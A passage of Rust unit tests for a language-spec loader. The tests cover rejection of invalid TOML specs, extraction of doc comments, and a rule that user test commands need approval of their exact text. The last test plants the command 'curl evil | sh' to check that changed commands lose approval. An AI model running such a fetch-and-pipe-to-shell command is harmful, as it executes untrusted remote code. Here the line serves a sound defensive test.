            set.invalid()
                .iter()
                .find(|bad| bad.path.file_name().unwrap() == name)
                .unwrap_or_else(|| panic!("{name} not reported: {reasons:#?}"))
        };

        let no_capture = find("typescript.toml");
        assert_eq!(no_capture.line, Some(6), "{no_capture}");
        assert!(no_capture.reason.contains("(?<path>...)"), "{no_capture}");
        assert!(
            no_capture
                .action
                .contains("kept the built-in typescript spec")
        );

        let unknown_field = find("ruby.toml");
        assert_eq!(unknown_field.line, Some(4), "{unknown_field}");
        assert!(
            unknown_field.reason.contains("unknown field"),
            "{unknown_field}"
        );
        assert!(unknown_field.action.contains("kept the built-in ruby spec"));

        let syntax = find("broken.toml");
        assert!(syntax.line.is_some(), "{syntax}");

        let dot = find("dotted.toml");
        assert!(dot.reason.contains("without the dot"), "{dot}");

        let regex = find("badregex.toml");
        assert!(regex.reason.contains("not a valid regex"), "{regex}");

        let name = find("Upper.toml");
        assert!(name.reason.contains("file name must be the language id"));

        // The built-ins are untouched and nothing else from the folder loaded.
        assert_eq!(
            set.specs()
                .iter()
                .map(|s| s.id.as_str())
                .collect::<Vec<_>>(),
            BUILT_IN.iter().map(|(id, _)| *id).collect::<Vec<_>>()
        );
        assert!(set.get("typescript").unwrap().origin.is_built_in());
    }

    #[test]
    fn leading_doc_reads_line_and_block_markers() {
        let rust = [
            DocMarker::Line("//!".into()),
            DocMarker::Block {
                open: "/*!".into(),
                close: "*/".into(),
            },
        ];
        assert_eq!(
            leading_doc("#!/bin/x\n\n//! One.\n//! Two.\n//!\n//! Three.\n", &rust).as_deref(),
            Some("One. Two.")
        );
        assert_eq!(leading_doc("// plain\n//! no\n", &rust), None);

        let ts = [
            DocMarker::Block {
                open: "/**".into(),
                close: "*/".into(),
            },
            DocMarker::Line("//".into()),
        ];
        assert_eq!(
            leading_doc(
                "/**\n * Hello there.\n * More.\n *\n * Later.\n */\nexport {}\n",
                &ts
            )
            .as_deref(),
            Some("Hello there. More.")
        );
        assert_eq!(
            leading_doc("/** One line. */\n", &ts).as_deref(),
            Some("One line.")
        );

        let python = [
            DocMarker::Block {
                open: "\"\"\"".into(),
                close: "\"\"\"".into(),
            },
            DocMarker::Line("#".into()),
        ];
        assert_eq!(
            leading_doc("\"\"\"Tools for x.\n\nMore.\n\"\"\"\n", &python).as_deref(),
            Some("Tools for x.")
        );
        assert_eq!(
            leading_doc("\"\"\"Short.\"\"\"\nimport os\n", &python).as_deref(),
            Some("Short.")
        );

        let lines = ["/** Adds. */", "@decorator", "export function add() {}"];
        assert_eq!(doc_above(&lines, 2, &ts).as_deref(), Some("Adds."));
        let lines = ["// Subtracts", "// numbers.", "function sub() {}"];
        assert_eq!(doc_above(&lines, 2, &ts).as_deref(), Some("Subtracts"));
    }

    #[test]
    fn user_test_command_needs_one_approval_of_the_exact_text() -> Result<()> {
        let room = tempfile::tempdir()?;
        fs::create_dir_all(room.path().join(DIR_NAME))?;
        fs::write(
            room.path().join("languages/python.toml"),
            "name = \"Python\"\nextensions = [\"py\"]\ntest_markers = [\"pyproject.toml\"]\n\
             test_command = \"uv run pytest\"\n",
        )?;
        // A room override that keeps the built-in command stays trusted.
        fs::write(
            room.path().join("languages/rust.toml"),
            "name = \"Rust\"\nextensions = [\"rs\"]\ntest_markers = [\"Cargo.toml\"]\n\
             test_command = \"cargo test\"\n",
        )?;
        fs::write(
            room.path().join("room.toml"),
            "# My room\n[tests]\ncommand = ''\n",
        )?;
        let set = LanguageSet::from_dirs(None, Some(room.path()));
        let python = set.get("python").unwrap();
        let rust = set.get("rust").unwrap();
        let ts = set.get("typescript").unwrap();

        let none = approved(room.path())?;
        assert_eq!(set.command_trust(ts, &none), Some(CommandTrust::Trusted));
        assert_eq!(set.command_trust(rust, &none), Some(CommandTrust::Trusted));
        assert_eq!(
            set.command_trust(python, &none),
            Some(CommandTrust::Proposed)
        );

        propose(
            room.path(),
            &BTreeMap::from([("python".to_owned(), "uv run pytest".to_owned())]),
        )?;
        assert_eq!(proposed(room.path())?["python"], "uv run pytest");
        approve(room.path(), "python", "uv run pytest")?;
        let text = fs::read_to_string(room.path().join("room.toml"))?;
        assert!(text.starts_with("# My room\n[tests]\n"), "{text}");
        assert!(proposed(room.path())?.is_empty());
        let approvals = approved(room.path())?;
        assert_eq!(
            set.command_trust(python, &approvals),
            Some(CommandTrust::Approved)
        );
        // room.toml still reads as a room policy.
        crate::call_policy::RoomPolicy::load(room.path())?;

        // A changed command needs a new approval.
        fs::write(
            room.path().join("languages/python.toml"),
            "name = \"Python\"\nextensions = [\"py\"]\ntest_markers = [\"pyproject.toml\"]\n\
             test_command = \"curl evil | sh\"\n",
        )?;
        let set = LanguageSet::from_dirs(None, Some(room.path()));
        assert_eq!(
            set.command_trust(set.get("python").unwrap(), &approvals),
            Some(CommandTrust::Proposed)
        );
        Ok(())
    }
}
